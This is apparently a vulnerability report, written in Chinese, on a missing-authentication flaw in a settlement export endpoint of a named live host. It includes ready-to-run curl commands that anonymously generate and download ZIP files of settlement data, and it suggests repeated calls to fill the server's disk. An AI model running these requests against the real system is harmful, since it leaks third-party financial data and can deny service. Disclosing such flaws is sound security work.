# mgapi.keledge.com /Settlement/ExportSettlementsByIds 非预期批量导出（匿名文件写入 DoS + 导出地址泄露）

## 前置条件
- 无需任何账号 / 登录态 / Token / Cookie / 签名，直连 https://mgapi.keledge.com（必要时 --resolve mgapi.keledge.com:443:220.181.178.12 并禁本地代理）。
- 后端为 .NET 风格接口信封（Success/Code/Description），Code=34 表示「用户还未登录」。

## 请求与命令

# 1) 匿名触发服务端生成导出 ZIP 并落盘
curl -sk -X POST 'https://mgapi.keledge.com/Settlement/ExportSettlementsByIds' \
  -d 'ids=1570148115967639552'

# 判据：HTTP 200 且 body 含 "Success":true + "Code":200，
#       Description 返回可公开访问的文件 URL：
#       {"Success":true,"Code":200,"Description":"https://mgapi.keledge.com/files/批量下载134388966725962394.zip"}

# 2) 下载生成的导出文件验证公开可访问
curl -sk -o out.zip 'https://mgapi.keledge.com/files/批量下载134388966725962394.zip'
# 判据：HTTP 200 且 Content-Type: application/zip，文件非空。

## 判定为何成立
- 全程无任何鉴权头 / Cookie / token，仅传 ids 即触发服务端生成 ZIP 并落盘到 wwwroot\files\批量下载{timestamp}.zip，返回的 Description 直接是公开可下载 URL。
- 对照组：POST /Settlement/Export 匿名 → Code=34「用户还未登录」；POST /Settlement/Create 匿名 → Code=34「用户还未登录」。同模块其他接口有鉴权，唯独 ExportSettlementsByIds 漏鉴权，确证是非预期访问。

## 影响面
- 匿名可反复调用该接口生成大量 ZIP 占用磁盘（DoS）。
- 泄露导出文件的下载地址（含结算数据）。

## 失败时的常见原因
- 返回 Code=34「用户还未登录」：该接口已加鉴权（修复后），或请求路径拼错。
- 返回 404：接口名大小写 / 路由不一致，或目标已下线该控制器。
- 生成 URL 打不开：目标已清理 wwwroot\files 下的临时文件，或文件被 CDN/WAF 拦截。